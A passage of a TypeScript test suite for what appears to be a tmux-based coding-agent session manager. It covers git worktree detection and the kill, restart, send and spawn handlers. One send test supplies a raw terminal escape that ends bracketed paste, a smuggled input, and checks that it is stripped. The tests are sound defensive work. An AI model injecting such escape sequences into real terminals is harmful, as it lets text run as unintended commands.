      } finally {
        git.restore();
      }
    });

    it("does not let a literal ~/.git collapse every home subdirectory into one project (S4)", async () => {
      const { internals } = createServer();
      internals.homeDir = "/Users/homie";
      const git = stubGitSpawn({
        stdout: "main\n/Users/homie\n/Users/homie/.git\n/Users/homie/.git\n",
      });
      const session = fakeSession("s1");
      session.cwd = "/Users/homie/notes";
      session.project = "notes";

      try {
        const enriched = await internals.enrichSession(session);

        // Git resolved mainRepoRoot to $HOME itself. Trusting that would
        // name every non-repo directory under home after the home
        // directory, so this must fall through to deriveProject's
        // $HOME-bounded walk instead, landing on the cwd's own basename.
        expect(enriched.mainRepoRoot).toBe("/Users/homie");
        expect(enriched.project).toBe("notes");
        expect(enriched.project).not.toBe("homie");
      } finally {
        git.restore();
      }
    });

    it("still guards when $HOME is a symlink, which git's answer never is (S4)", async () => {
      // `mainRepoRoot` comes from `git rev-parse --path-format=absolute`, which
      // resolves symlinks. An unresolved home therefore never compares equal to
      // it, and on a machine with a relocated home the guard silently stopped
      // firing: `resolvedHomeDir` is what keeps the two comparable.
      const fixture = realpathSync(mkdtempSync(join(tmpdir(), "ccmux-s4-")));
      const realHome = join(fixture, "real-home");
      const linkedHome = join(fixture, "linked-home");
      mkdirSync(join(realHome, "notes"), { recursive: true });
      symlinkSync(realHome, linkedHome);
      const gitAnswer = `main\n${realHome}\n${realHome}/.git\n${realHome}/.git\n`;

      const unresolved = createServer();
      unresolved.internals.homeDir = linkedHome;
      const resolved = createServer();
      resolved.internals.homeDir = resolvedHomeDir(linkedHome);
      const git = stubGitSpawn({ stdout: gitAnswer });
      try {
        const inHome = (server: typeof unresolved) => {
          const session = fakeSession("s1");
          session.cwd = join(realHome, "notes");
          session.project = "notes";
          return server.internals.enrichSession(session);
        };

        // The bug: git says $HOME, the guard compares against a link and lets
        // the home directory's own name through.
        expect((await inHome(unresolved)).project).toBe("real-home");
        expect((await inHome(resolved)).project).toBe("notes");
      } finally {
        git.restore();
        rmSync(fixture, { recursive: true, force: true });
      }
    });

    it("initializes the $HOME boundary from the resolved home directory (S4)", async () => {
      // The field the guard reads must come through the resolver, not a raw
      // `homedir()`; on a machine whose home is a link this is the difference
      // between the guard working and doing nothing.
      const { internals } = createServer();
      expect(internals.homeDir).toBe(realpathSync(homedir()));
    });

    it("does not suppress git's project name when mainRepoRoot is merely under home, not $HOME itself (S4)", async () => {
      // A real repo checked out under home (e.g. ~/dotfiles) is not the
      // pattern the guard targets: only mainRepoRoot === $HOME exactly
      // triggers it, so an ordinary repo elsewhere under home keeps
      // grouping by its own name.
      const { internals } = createServer();
      internals.homeDir = "/Users/homie";
      const git = stubGitSpawn({
        stdout:
          "main\n/Users/homie/dotfiles\n/Users/homie/dotfiles/.git\n/Users/homie/dotfiles/.git\n",
      });
      const session = fakeSession("s1");
      session.cwd = "/Users/homie/dotfiles";

      try {
        const enriched = await internals.enrichSession(session);

        expect(enriched.mainRepoRoot).toBe("/Users/homie/dotfiles");
        expect(enriched.project).toBe("dotfiles");
      } finally {
        git.restore();
      }
    });

    it("warns once when git echoes an unrecognized flag back, the real old-git shape (O3)", async () => {
      // Real git on a version without `--path-format` doesn't just fail to
      // answer it - it echoes the flag back as an EXTRA stdout line and
      // still answers the rest of the argv, so the actual shape is 5
      // lines, not 4: the echoed flag, then branch/topLevel/gitDir/
      // commonDir in argument order. A 4-line mock of this case is a shape
      // real git cannot produce, and it hid that the length gate used to
      // return UNKNOWN_GIT_INFO before the warning check ever ran.
      const { internals } = createServer();
      const warn = spyOn(console, "warn").mockImplementation(() => {});
      const git = stubGitSpawn({
        stdout:
          "--path-format=absolute\nmain\n/Users/test/proj\n/Users/test/proj/.git\n/Users/test/proj/.git\n",
      });

      try {
        const enriched = await internals.enrichSession(fakeSession("s1"));

        expect(warn).toHaveBeenCalledTimes(1);
        expect(warn.mock.calls[0]?.[0]).toContain("older than 2.31");
        expect(enriched.gitBranch).toBeNull();
        expect(enriched.isWorktree).toBe(false);
        expect(enriched.mainRepoRoot).toBeNull();
        expect(enriched.worktreeRoot).toBeNull();

        // Said once, not per lookup: a second session on a different cwd
        // hits the same unanswerable git, but the warning doesn't repeat.
        const secondSession = fakeSession("s2");
        secondSession.cwd = "/Users/test/other";
        await internals.enrichSession(secondSession);
        expect(warn).toHaveBeenCalledTimes(1);
      } finally {
        git.restore();
        warn.mockRestore();
      }
    });

    it("coalesces concurrent lookups for one cwd onto a single git spawn", async () => {
      const { internals } = createServer();
      // Held in flight so all 20 callers arrive before the first resolves.
      const git = stubGitSpawn({
        stdout: "main\n/repo\n/repo/.git\n/repo/.git\n",
        delayMs: 5,
      });

      try {
        const enriched = await Promise.all(
          Array.from({ length: 20 }, (_, i) =>
            internals.enrichSession(fakeSession(`s${i}`)),
          ),
        );

        expect(git.argv).toHaveLength(1);
        expect(enriched.every((e) => e.gitBranch === "main")).toBe(true);
      } finally {
        git.restore();
      }
    });

    it("does not cache a thrown git spawn; the next call retries", async () => {
      const { internals } = createServer();
      const git = stubGitSpawn({ throws: true });

      try {
        const first = await internals.enrichSession(fakeSession("s1"));
        expect(first.gitBranch).toBeNull();

        await internals.enrichSession(fakeSession("s2"));

        expect(git.argv).toHaveLength(2);
      } finally {
        git.restore();
      }
    });

    it("caches a non-repo answer instead of re-spawning git", async () => {
      const { internals } = createServer();
      // Exit 128 is a real answer about this cwd (not a repo), unlike a throw.
      const git = stubGitSpawn({ exitCode: 128 });

      try {
        await internals.enrichSession(fakeSession("s1"));
        await internals.enrichSession(fakeSession("s2"));

        expect(git.argv).toHaveLength(1);
      } finally {
        git.restore();
      }
    });

    it("reports nothing when git echoes a flag it doesn't understand", async () => {
      // `rev-parse` prints an unsupported option back verbatim AND exits 0,
      // so an older git (or a shim that drops unknown flags) would hand us
      // `--git-common-dir` as a "path" that compares unequal to the git dir
      // - marking every session on the machine a worktree. Weaker than the
      // substring test this replaced, so it is gated explicitly.
      const { internals } = createServer();
      const git = stubGitSpawn({
        stdout: "main\n--show-toplevel\n--git-dir\n--git-common-dir\n",
      });
      const warn = spyOn(console, "warn").mockImplementation(() => {});

      try {
        const enriched = await internals.enrichSession(fakeSession("s1"));

        expect(enriched.isWorktree).toBe(false);
        expect(enriched.mainRepoRoot).toBeNull();
        expect(enriched.worktreeRoot).toBeNull();
        // Falls back to the log-derived branch rather than "main" from a
        // reply we can't trust.
        expect(enriched.gitBranch).toBeNull();

        // Losing every row's branch and worktree marker silently leaves the
        // user with no way to find out why, so it is said once...
        expect(warn).toHaveBeenCalledTimes(1);
        expect(warn.mock.calls[0][0]).toContain("2.31");

        // ...and only once, however many cwds hit the same broken git.
        internals.gitInfoCache.clear();
        await internals.enrichSession(fakeSession("s2"));
        expect(warn).toHaveBeenCalledTimes(1);
      } finally {
        warn.mockRestore();
        git.restore();
      }
    });

    it("keeps project and the worktree facts from disagreeing after a topology change", async () => {
      // The two used to come from caches with different lifetimes: git info
      // expires after 30s, `deriveProject`'s walk cache never evicts. A cwd
      // that BECOMES a worktree (git allows `worktree add` into an existing
      // empty directory) then grouped under the stale name forever while its
      // label named the new repo - a contradiction only a daemon restart
      // could clear.
      const paneCache = new Map<string, TmuxPane>([
        ["%9", fakePane({ paneId: "%9", currentPath: "/src/scratch" })],
      ]);
      const server = createServer(undefined, paneCache).internals;

      const before = stubGitSpawn({
        stdout: "main\n/src/scratch\n/src/scratch/.git\n/src/scratch/.git\n",
      });
      let enriched;
      try {
        enriched = await server.enrichSession(fakeSession("s1", "%9"));
      } finally {
        before.restore();
      }
      expect(enriched.project).toBe("scratch");
      expect(enriched.isWorktree).toBe(false);

      // Same cwd, now a worktree of `myrepo`. Expire the git cache the way
      // the TTL does; nothing expires a project cache, which is the point.
      server.gitInfoCache.clear();
      const after = stubGitSpawn({
        stdout:
          "feat\n/src/scratch\n/repos/myrepo/.git/worktrees/feat\n/repos/myrepo/.git\n",
      });
      try {
        enriched = await server.enrichSession(fakeSession("s1", "%9"));
      } finally {
        after.restore();
      }

      expect(enriched.isWorktree).toBe(true);
      expect(enriched.mainRepoRoot).toBe("/repos/myrepo");
      // The row groups where its label says it lives.
      expect(enriched.project).toBe("myrepo");
    });

    it("names the worktree from its root, not from a pane sitting in a subdirectory", async () => {
      const { internals } = createServer();
      const git = stubGitSpawn({
        stdout:
          "feat\n/trees/parking\n/repo/.git/worktrees/parking\n/repo/.git\n",
      });
      const session = fakeSession("s1");
      session.cwd = "/trees/parking/src/tui";

      try {
        const enriched = await internals.enrichSession(session);

        expect(enriched.worktreeRoot).toBe("/trees/parking");
      } finally {
        git.restore();
      }
    });

    it("derives project from the same cwd the git facts come from", async () => {
      // A pane that `cd`s out of the directory the log recorded used to move
      // the branch and worktree marker (pane cwd) while leaving `project`
      // (log cwd) behind, so the row grouped under one repo and showed
      // another's branch.
      const root = realpathSync(mkdtempSync(join(tmpdir(), "ccmux-cwd-")));
      try {
        const repo = join(root, "other-repo");
        mkdirSync(join(repo, ".git"), { recursive: true });
        const paneCache = new Map<string, TmuxPane>([
          ["%9", fakePane({ paneId: "%9", currentPath: repo })],
        ]);
        const { internals } = createServer(undefined, paneCache);
        const session = fakeSession("s1", "%9");

        const enriched = await internals.enrichSession(session);

        expect(session.project).toBe("proj"); // log-derived, left alone
        expect(enriched.project).toBe("other-repo");
      } finally {
        rmSync(root, { recursive: true, force: true });
      }
    });

    it("tells a real worktree from its main checkout (real git)", async () => {
      // The stubbed cases above pin the parsing; this one pins the premise —
      // that `--git-dir` and `--git-common-dir` really do diverge for a
      // linked worktree and agree for the checkout it was added from.
      // realpath'd: git records the worktree's gitdir by real path, and on
      // macOS `/tmp` is a symlink, so the raw mkdtemp path would not match.
      const root = realpathSync(mkdtempSync(join(tmpdir(), "ccmux-wt-")));
      const main = join(root, "repo");
      const worktree = join(root, "trees", "feature");
      try {
        mkdirSync(main);
        runFixtureGit(main, "init", "-q", "-b", "main");
        runFixtureGit(main, "commit", "-q", "--allow-empty", "-m", "init");
        runFixtureGit(main, "worktree", "add", "-q", "-b", "feature", worktree);

        const { internals } = createServer();
        const mainSession = fakeSession("s1");
        mainSession.cwd = main;
        const worktreeSession = fakeSession("s2");
        worktreeSession.cwd = worktree;

        const enrichedMain = await internals.enrichSession(mainSession);
        const enrichedWorktree = await internals.enrichSession(worktreeSession);

        expect(enrichedMain.isWorktree).toBe(false);
        expect(enrichedMain.mainRepoRoot).toBe(main);
        expect(enrichedWorktree.isWorktree).toBe(true);
        expect(enrichedWorktree.gitBranch).toBe("feature");
        // Both checkouts point at the same main root, which is what
        // worktree management keys off.
        expect(enrichedWorktree.mainRepoRoot).toBe(main);
      } finally {
        rmSync(root, { recursive: true, force: true });
      }
    });

    it("treats an unborn HEAD (fresh git init) as no branch, not a phantom one", async () => {
      // Real fixture: `git init` exits 128 on `rev-parse` but still prints a
      // lone `HEAD` line, which an ungated parse would show as a branch.
      const dir = mkdtempSync(join(tmpdir(), "ccmux-unborn-"));
      try {
        runFixtureGit(dir, "init", "-q");
        const { internals } = createServer();
        const session = fakeSession("s1");
        session.cwd = dir;
        session.gitBranch = null;

        const enriched = await internals.enrichSession(session);

        expect(enriched.gitBranch).toBeNull();
        expect(enriched.isWorktree).toBe(false);
      } finally {
        rmSync(dir, { recursive: true, force: true });
      }
    });
  });

  describe("handleRestartSession", () => {
    it("should return 404 for unknown session", async () => {
      const { internals } = createServer();

      const response = await internals.handleRestartSession("nonexistent", {});
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(404);
      expect(data.error).toBe("Session not found");
    });

    it("should return 400 for session without tmux pane", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );

      const response = await internals.handleRestartSession("s1", {});
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(400);
      expect(data.error).toBe("Session has no associated tmux pane");
    });

    it("should return 400 for codex session without native session id", async () => {
      const { manager, internals } = createServer();
      manager.createPaneTrackedSession({
        agentType: "codex",
        paneId: "%1",
        cwd: "/Users/test/proj",
        pid: 12345,
      });

      const response = await internals.handleRestartSession("codex_pane1", {});
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(400);
      expect(data.error).toBe(
        "Session has no native Codex session ID for resume",
      );
    });

    it("returns 409 when the pane is unbound during the kill-wait", async () => {
      // The early guard held before the ≤5s kill-wait, but the binder can unbind
      // the pane mid-wait. The handler must bail, not run `send-keys -t null`.
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%7");
      manager.setPid("s1", 999999); // enters the kill-wait; process.kill is spied

      const killSpy = spyOn(process, "kill").mockImplementation(((
        _pid: number,
        signal?: string | number,
      ) => {
        // Liveness probe (signal 0): simulate the pane being unbound during
        // the wait, then report the process gone so the loop breaks.
        if (signal === 0) {
          manager.setTmuxPane("s1", null);
          const err = new Error("no such process") as NodeJS.ErrnoException;
          err.code = "ESRCH";
          throw err;
        }
        return true; // SIGTERM: pretend it landed
      }) as typeof process.kill);

      try {
        const response = await internals.handleRestartSession("s1", {});
        const data = (await response.json()) as { error: string };
        expect(response.status).toBe(409);
        expect(data.error).toContain("closed during restart");
      } finally {
        killSpy.mockRestore();
      }
    });
  });

  describe("handleHealth", () => {
    it("should report matched and tracked session counts separately", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.createSession(
        "s2",
        "/Users/test/.claude/projects/-Users-test-proj/s2.jsonl",
      );
      manager.createSession(
        "s3",
        "/Users/test/.claude/projects/-Users-test-proj/s3.jsonl",
      );
      manager.setTmuxPane("s1", "%1");
      manager.setTmuxPane("s2", "%2");
      // Hidden: pane-tracked without a pane (native s3 stays visible as an
      // unbound row).
      manager.createPaneTrackedSession({
        agentType: "codex",
        paneId: "%9",
        cwd: "/Users/test/proj",
        pid: 42,
      });
      manager.setTmuxPane("codex_pane9", null);

      const response = internals.handleHealth({});
      const data = (await response.json()) as {
        sessions: number;
        trackedSessions: number;
      };

      expect(data.sessions).toBe(3);
      expect(data.trackedSessions).toBe(4);
    });
  });

  describe("resolveSession", () => {
    it("should find session by exact ID", () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );

      const session = internals.resolveSession("s1");
      expect(session).toBeDefined();
      expect(session!.id).toBe("s1");
    });

    it("should fall back to pane ID lookup", () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%5");

      const session = internals.resolveSession("%5");
      expect(session).toBeDefined();
      expect(session!.id).toBe("s1");
    });

    it("should return undefined for unknown ID", () => {
      const { internals } = createServer();

      expect(internals.resolveSession("nonexistent")).toBeUndefined();
    });

    it("should prefer exact ID match over pane ID", () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.createSession(
        "s2",
        "/Users/test/.claude/projects/-Users-test-proj/s2.jsonl",
      );
      manager.setTmuxPane("s2", "%1");

      // "s1" matches by exact ID, not by pane
      const session = internals.resolveSession("s1");
      expect(session!.id).toBe("s1");
    });
  });

  describe("handleKillSession", () => {
    it("should return 404 for unknown session", async () => {
      const { internals } = createServer();

      const response = await internals.handleKillSession("nonexistent", {});
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(404);
      expect(data.error).toBe("Session not found");
    });

    it("should return 400 for session without PID", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );

      const response = await internals.handleKillSession("s1", {});
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(400);
      expect(data.error).toBe("Session has no associated process");
    });

    it("should SIGTERM a normal (non-background) session's pid and remove the row once it dies", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setPid("s1", 999999);

      const killSpy = spyOn(process, "kill").mockImplementation(((
        _pid: number,
        signal?: string | number,
      ) => {
        // Liveness probe (signal 0): report the process gone, so the
        // post-SIGTERM wait resolves at once. Real processes are covered by
        // `server.kill.test.ts`, which spawns them.
        if (signal === 0) {
          const err = new Error("no such process") as NodeJS.ErrnoException;
          err.code = "ESRCH";
          throw err;
        }
        return true; // SIGTERM: pretend it landed
      }) as typeof process.kill);

      try {
        const response = await internals.handleKillSession("s1", {});
        const data = (await response.json()) as {
          success: boolean;
          killed: boolean;
        };

        expect(data.success).toBe(true);
        expect(data.killed).toBe(true);
        expect(response.status).toBe(200);
        expect(killSpy).toHaveBeenCalledWith(999999, "SIGTERM");
        // Removal is the daemon's job now, so the `session_removed` broadcast
        // reaches every client instead of each one removing the row locally.
        expect(manager.getSession("s1")).toBeUndefined();
      } finally {
        killSpy.mockRestore();
      }
    });

    it("should run the agent's backgroundStopCommand and report success without removing the row", async () => {
      const { manager, internals } = createServer();
      // Worker pid is supervisor-owned; ccmux must not SIGTERM it directly.
      manager.createBackgroundSession({
        daemonShort: "sup-k",
        pid: 424242,
        cwd: "/private/tmp",
        logPath: null,
        version: null,
        status: "working",
        attentionType: null,
        pendingTool: null,
        lastPrompt: null,
        lastActivityAt: null,
      });

      const originalBunSpawn = Bun.spawn;
      let spawnedArgv: string[] | undefined;
      Bun.spawn = ((argv: string[]) => {
        spawnedArgv = argv;
        return {
          exited: Promise.resolve(0),
          stdout: new Blob([""]).stream(),
          stderr: new Blob([""]).stream(),
        };
      }) as unknown as typeof Bun.spawn;

      try {
        const response = await internals.handleKillSession("sup-k", {});
        const data = (await response.json()) as { success: boolean };

        expect(response.status).toBe(200);
        expect(data.success).toBe(true);
        expect(spawnedArgv).toEqual(["claude", "stop", "sup-k"]);
        // Removal is event-driven (the roster watcher), never immediate.
        expect(manager.getSession("sup-k")).toBeDefined();
      } finally {
        Bun.spawn = originalBunSpawn;
      }
    });

    it("should return 500 with stderr when backgroundStopCommand exits nonzero", async () => {
      const { manager, internals } = createServer();
      manager.createBackgroundSession({
        daemonShort: "sup-k",
        pid: 424242,
        cwd: "/private/tmp",
        logPath: null,
        version: null,
        status: "working",
        attentionType: null,
        pendingTool: null,
        lastPrompt: null,
        lastActivityAt: null,
      });

      const originalBunSpawn = Bun.spawn;
      Bun.spawn = ((_argv: string[]) => ({
        exited: Promise.resolve(1),
        stdout: new Blob([""]).stream(),
        stderr: new Blob(["worker not found\n"]).stream(),
      })) as unknown as typeof Bun.spawn;

      try {
        const response = await internals.handleKillSession("sup-k", {});
        const data = (await response.json()) as { error: string };

        expect(response.status).toBe(500);
        expect(data.error).toContain("worker not found");
      } finally {
        Bun.spawn = originalBunSpawn;
      }
    });

    it("should report success when the stop fails only because the worker was already gone", async () => {
      const { manager, internals } = createServer();
      manager.createBackgroundSession({
        daemonShort: "sup-k",
        pid: 424242,
        cwd: "/private/tmp",
        logPath: null,
        version: null,
        status: "working",
        attentionType: null,
        pendingTool: null,
        lastPrompt: null,
        lastActivityAt: null,
      });

      const originalBunSpawn = Bun.spawn;
      // Verbatim `claude stop <gone-short>` output: a second `x` inside the
      // removal window must not report a failure for a stop that landed.
      Bun.spawn = ((_argv: string[]) => ({
        exited: Promise.resolve(1),
        stdout: new Blob([""]).stream(),
        stderr: new Blob([
          "No job matching 'sup-k'. Run 'claude agents' to list running sessions.\n",
        ]).stream(),
      })) as unknown as typeof Bun.spawn;

      try {
        const response = await internals.handleKillSession("sup-k", {});
        const data = (await response.json()) as { success: boolean };

        expect(response.status).toBe(200);
        expect(data.success).toBe(true);
      } finally {
        Bun.spawn = originalBunSpawn;
      }
    });

    it("should return 400 when the background session's agent has no backgroundStopCommand", async () => {
      const claudeWithoutStop: AgentDef = {
        ...BUILTIN_AGENTS.find((a) => a.name === "claude")!,
        backgroundStopCommand: undefined,
      };
      const { manager, internals } = createServer(
        undefined,
        undefined,
        undefined,
        undefined,
        (agentType: string) =>
          agentType === "claude" ? claudeWithoutStop : undefined,
      );
      manager.createBackgroundSession({
        daemonShort: "sup-k",
        pid: 424242,
        cwd: "/private/tmp",
        logPath: null,
        version: null,
        status: "working",
        attentionType: null,
        pendingTool: null,
        lastPrompt: null,
        lastActivityAt: null,
      });

      const response = await internals.handleKillSession("sup-k", {});
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(400);
      expect(data.error).toContain("read-only");
      expect(data.error).toContain("no stop command");
    });
  });

  describe("handleSendToSession", () => {
    it("should return 404 for unknown session", async () => {
      const { internals } = createServer();
      const req = new Request("http://localhost/sessions/x/send", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ text: "hello" }),
      });

      const response = await internals.handleSendToSession(
        "nonexistent",
        req,
        {},
      );
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(404);
      expect(data.error).toBe("Session not found");
    });

    it("should return 400 for session without pane", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );

      const req = new Request("http://localhost/sessions/s1/send", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ text: "hello" }),
      });

      const response = await internals.handleSendToSession("s1", req, {});
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(400);
      expect(data.error).toBe("Session has no associated tmux pane");
    });

    it("should return 400 for invalid JSON body", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%1");

      const req = new Request("http://localhost/sessions/s1/send", {
        method: "POST",
        body: "not json",
      });

      const response = await internals.handleSendToSession("s1", req, {});
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(400);
      expect(data.error).toBe("Invalid JSON body");
    });

    it("should return 400 for missing text field", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%1");

      const req = new Request("http://localhost/sessions/s1/send", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({}),
      });

      const response = await internals.handleSendToSession("s1", req, {});
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(400);
      expect(data.error).toBe("Missing or invalid 'text' field");
    });

    it("should return 400 for multiline text exceeding the paste cap", async () => {
      const { manager, internals } = createServer();
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%1");

      const req = new Request("http://localhost/sessions/s1/send", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ text: "x\n".repeat(32_769) }), // > 65,536 chars
      });

      const response = await internals.handleSendToSession("s1", req, {});
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(400);
      expect(data.error).toBe(
        "Text exceeds maximum length of 65,536 characters",
      );
    });

    it("routes an 11k single-line payload through the paste path instead of rejecting", async () => {
      const paneSendDeps = {
        sendLiteralToPane: mock(async () => true),
        sendPromptToPane: mock(async () => true),
      };
      const { manager, internals } = createServer(
        undefined,
        undefined,
        undefined,
        undefined,
        undefined,
        paneSendDeps,
      );
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%1");

      const longSingleLine = "x".repeat(11_000);
      const response = await internals.handleSendToSession(
        "s1",
        new Request("http://localhost/sessions/s1/send", {
          method: "POST",
          body: JSON.stringify({ text: longSingleLine }),
        }),
        {},
      );

      expect(response.status).toBe(200);
      expect(paneSendDeps.sendPromptToPane).toHaveBeenCalledWith(
        "%1",
        longSingleLine,
        true,
      );
      expect(paneSendDeps.sendLiteralToPane).not.toHaveBeenCalled();
    });

    it("routes single-line text through literal delivery with enter threading", async () => {
      const paneSendDeps = {
        sendLiteralToPane: mock(async () => true),
        sendPromptToPane: mock(async () => true),
      };
      const { manager, internals } = createServer(
        undefined,
        undefined,
        undefined,
        undefined,
        undefined,
        paneSendDeps,
      );
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%1");

      const response = await internals.handleSendToSession(
        "s1",
        new Request("http://localhost/sessions/s1/send", {
          method: "POST",
          body: JSON.stringify({ text: "hello", enter: false }),
        }),
        {},
      );

      expect(response.status).toBe(200);
      expect(paneSendDeps.sendLiteralToPane).toHaveBeenCalledWith(
        "%1",
        "hello",
        false,
      );
      expect(paneSendDeps.sendPromptToPane).not.toHaveBeenCalled();
    });

    it("routes multiline text through bracketed-paste delivery with enter threading", async () => {
      const paneSendDeps = {
        sendLiteralToPane: mock(async () => true),
        sendPromptToPane: mock(async () => true),
      };
      const { manager, internals } = createServer(
        undefined,
        undefined,
        undefined,
        undefined,
        undefined,
        paneSendDeps,
      );
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%1");

      const response = await internals.handleSendToSession(
        "s1",
        new Request("http://localhost/sessions/s1/send", {
          method: "POST",
          body: JSON.stringify({ text: "line one\nline two", enter: false }),
        }),
        {},
      );

      expect(response.status).toBe(200);
      expect(paneSendDeps.sendPromptToPane).toHaveBeenCalledWith(
        "%1",
        "line one\nline two",
        false,
      );
      expect(paneSendDeps.sendLiteralToPane).not.toHaveBeenCalled();
    });

    it("returns 500 when pane delivery fails", async () => {
      const paneSendDeps = {
        sendLiteralToPane: mock(async () => false),
        sendPromptToPane: mock(async () => true),
      };
      const { manager, internals } = createServer(
        undefined,
        undefined,
        undefined,
        undefined,
        undefined,
        paneSendDeps,
      );
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%1");

      const response = await internals.handleSendToSession(
        "s1",
        new Request("http://localhost/sessions/s1/send", {
          method: "POST",
          body: JSON.stringify({ text: "hello" }),
        }),
        {},
      );

      expect(response.status).toBe(500);
      expect(await response.json()).toEqual({
        error: "Failed to send to session",
      });
    });

    it("strips control chars (e.g. a raw ESC) before delivery, keeping tabs and newlines", async () => {
      const paneSendDeps = {
        sendLiteralToPane: mock(async () => true),
        sendPromptToPane: mock(async () => true),
      };
      const { manager, internals } = createServer(
        undefined,
        undefined,
        undefined,
        undefined,
        undefined,
        paneSendDeps,
      );
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%1");

      const response = await internals.handleSendToSession(
        "s1",
        new Request("http://localhost/sessions/s1/send", {
          method: "POST",
          body: JSON.stringify({
            text: "line one\x1b[201~\tline\ttwo\nline three",
          }),
        }),
        {},
      );

      expect(response.status).toBe(200);
      expect(paneSendDeps.sendPromptToPane).toHaveBeenCalledWith(
        "%1",
        "line one[201~\tline\ttwo\nline three",
        true,
      );
    });

    it("returns 400 for a payload that strips to empty, and never reaches the pane", async () => {
      const paneSendDeps = {
        sendLiteralToPane: mock(async () => true),
        sendPromptToPane: mock(async () => true),
      };
      const { manager, internals } = createServer(
        undefined,
        undefined,
        undefined,
        undefined,
        undefined,
        paneSendDeps,
      );
      manager.createSession(
        "s1",
        "/Users/test/.claude/projects/-Users-test-proj/s1.jsonl",
      );
      manager.setTmuxPane("s1", "%1");

      const response = await internals.handleSendToSession(
        "s1",
        new Request("http://localhost/sessions/s1/send", {
          method: "POST",
          body: JSON.stringify({ text: "\x1b\x1b" }),
        }),
        {},
      );
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(400);
      expect(data.error).toBe(
        "Text is empty after control-character sanitization",
      );
      expect(paneSendDeps.sendLiteralToPane).not.toHaveBeenCalled();
      expect(paneSendDeps.sendPromptToPane).not.toHaveBeenCalled();
    });
  });

  describe("handleSpawn", () => {
    it("should return 400 for invalid JSON body", async () => {
      const { internals } = createServer();
      const req = new Request("http://localhost/spawn", {
        method: "POST",
        body: "not json",
      });

      const response = await internals.handleSpawn(req, {});
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(400);
      expect(data.error).toBe("Invalid JSON body");
    });

    it("should return 400 for missing cwd", async () => {
      const { internals } = createServer();
      const req = new Request("http://localhost/spawn", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ agent: "claude" }),
      });

      const response = await internals.handleSpawn(req, {});
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(400);
      expect(data.error).toBe("Missing or invalid 'cwd' field");
    });

    it("should return 400 for non-existent cwd", async () => {
      const { internals } = createServer();
      const req = new Request("http://localhost/spawn", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ agent: "claude", cwd: "/nonexistent/path" }),
      });

      const response = await internals.handleSpawn(req, {});
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(400);
      expect(data.error).toBe("Directory does not exist: /nonexistent/path");
    });

    it("should return 400 for cwd that is a file, not a directory", async () => {
      const { internals } = createServer();
      const req = new Request("http://localhost/spawn", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ agent: "claude", cwd: "/etc/hosts" }),
      });

      const response = await internals.handleSpawn(req, {});
      const data = (await response.json()) as { error: string };

      expect(response.status).toBe(400);
      expect(data.error).toBe("Not a directory: /etc/hosts");
    });

    it("should return 400 for a resume value with shell metacharacters", async () => {
      const { internals } = createServer();
      const req = new Request("http://localhost/spawn", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
